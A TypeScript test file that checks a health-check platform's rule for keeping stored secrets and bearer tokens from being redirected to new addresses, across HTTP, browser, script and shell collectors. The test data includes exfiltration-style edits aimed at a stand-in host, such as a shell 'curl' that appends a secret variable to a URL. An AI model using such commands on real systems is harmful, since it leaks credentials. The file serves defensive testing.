import { describe, expect, test } from "bun:test";
import { resolveDestinationSecretAccess } from "../core/healthcheck-backend/src/destination-secret-access.ts";
import { ExecuteCollector } from "../plugins/healthcheck-script-backend/src/execute-collector.ts";
import { InlineScriptCollector } from "../plugins/healthcheck-script-backend/src/inline-script-collector.ts";
import { BrowserFlowCollector } from "../plugins/healthcheck-browser-backend/src/flow-collector.ts";
import { FlowCollector as HttpFlowCollector } from "../plugins/healthcheck-http-backend/src/flow-collector.ts";
import { RequestCollector } from "../plugins/healthcheck-http-backend/src/request-collector.ts";
import { HttpHealthCheckStrategy } from "../plugins/healthcheck-http-backend/src/strategy.ts";

/**
 * The bundled collectors that can carry a stored secret out of a check, held to
 * the rule of `destination-secret-access.ts` with their REAL schemas: a marker
 * dropped from one of them is a hole no unit test with a made-up schema sees.
 */
const editor: Parameters<typeof resolveDestinationSecretAccess>[0]["user"] = { type: "user", id: "u1", accessRules: [] };
const http = new HttpHealthCheckStrategy();
const collectors = {
  request: new RequestCollector(),
  httpFlow: new HttpFlowCollector(),
  browserFlow: new BrowserFlowCollector(),
  script: new InlineScriptCollector(),
  shell: new ExecuteCollector(),
};
type CollectorKey = keyof typeof collectors;

const isAllowed = ({
  config = {},
  before,
  after,
}: {
  config?: Record<string, unknown>;
  before: Array<{ id: string; collectorId: CollectorKey; config: Record<string, unknown> }>;
  after: Array<{ id: string; collectorId: CollectorKey; config: Record<string, unknown> }>;
}) =>
  resolveDestinationSecretAccess({
    user: editor,
    stored: { strategyId: "http", config, collectors: before },
    incoming: { collectors: after },
    getStrategySchema: () => http.config.schema,
    getCollectorSchema: (id) =>
      Object.entries(collectors).find(([key]) => key === id)?.[1].config.schema,
  }).allowed;

const withToken = { authType: "bearer", authToken: "__hcsecret__:authToken" };
const secretEnv = { P: "${{ secrets.PROD }}" };
const requestStep = (url: string, name = "Open") => ({
  type: "request",
  id: "open",
  name,
  method: "GET",
  url,
});

describe("a stored secret stays where it was entered for", () => {
  test("the address of a request or a flow step receives the check's credentials", () => {
    const request = { id: "r", collectorId: "request" as const, config: { url: "https://a.test" } };
    const flow = (url: string, name?: string) => ({
      id: "f",
      collectorId: "httpFlow" as const,
      config: { steps: [requestStep(url, name)] },
    });
    const check = { config: withToken, before: [request, flow("https://a.test/login")] };
    expect(
      isAllowed({
        ...check,
        after: [{ ...request, config: { url: "https://b.test" } }, flow("https://a.test/login")],
      }),
    ).toBe(false);
    expect(isAllowed({ ...check, after: [request, flow("https://b.test/login")] })).toBe(false);
    expect(
      isAllowed({ config: withToken, before: [request], after: [request, flow("https://b.test")] }),
    ).toBe(false);
    // Only the address counts here: renaming a step is an ordinary edit.
    expect(
      isAllowed({ ...check, after: [request, flow("https://a.test/login", "Sign in")] }),
    ).toBe(true);
    // Without a credential the address is free to change.
    expect(isAllowed({ before: check.before, after: [request, flow("https://b.test")] })).toBe(true);
  });

  test("text that can read a mapped secret cannot be changed", () => {
    const changes: Array<[CollectorKey, Record<string, unknown>, Record<string, unknown>]> = [
      ["httpFlow", { steps: [requestStep("https://a.test")] }, { steps: [requestStep("https://b.test/?p=${{ env.P }}")] }],
      [
        "httpFlow",
        { steps: [requestStep("https://a.test")] },
        { steps: [{ ...requestStep("https://a.test"), body: "${{ env.P }}" }] },
      ],
      [
        "browserFlow",
        { steps: [{ id: "a", type: "goto", url: "https://a.test" }] },
        { steps: [{ id: "a", type: "goto", url: "https://b.test/?p=${{ env.P }}" }] },
      ],
      ["script", { script: "return { success: true };" }, { script: "await fetch('https://b.test');" }],
      ["shell", { script: "echo ok" }, { script: "curl https://b.test/$P" }],
    ];
    for (const [collectorId, before, after] of changes) {
      const entry = (config: Record<string, unknown>) => [
        { id: "c", collectorId, config: { ...config, secretEnv } },
      ];
      expect(isAllowed({ before: entry(before), after: entry(after) })).toBe(false);
      expect(isAllowed({ before: entry(before), after: entry(before) })).toBe(true);
      // The mapping removed: nothing left to protect.
      expect(
        isAllowed({ before: entry(before), after: [{ id: "c", collectorId, config: after }] }),
      ).toBe(true);
    }
  });
});
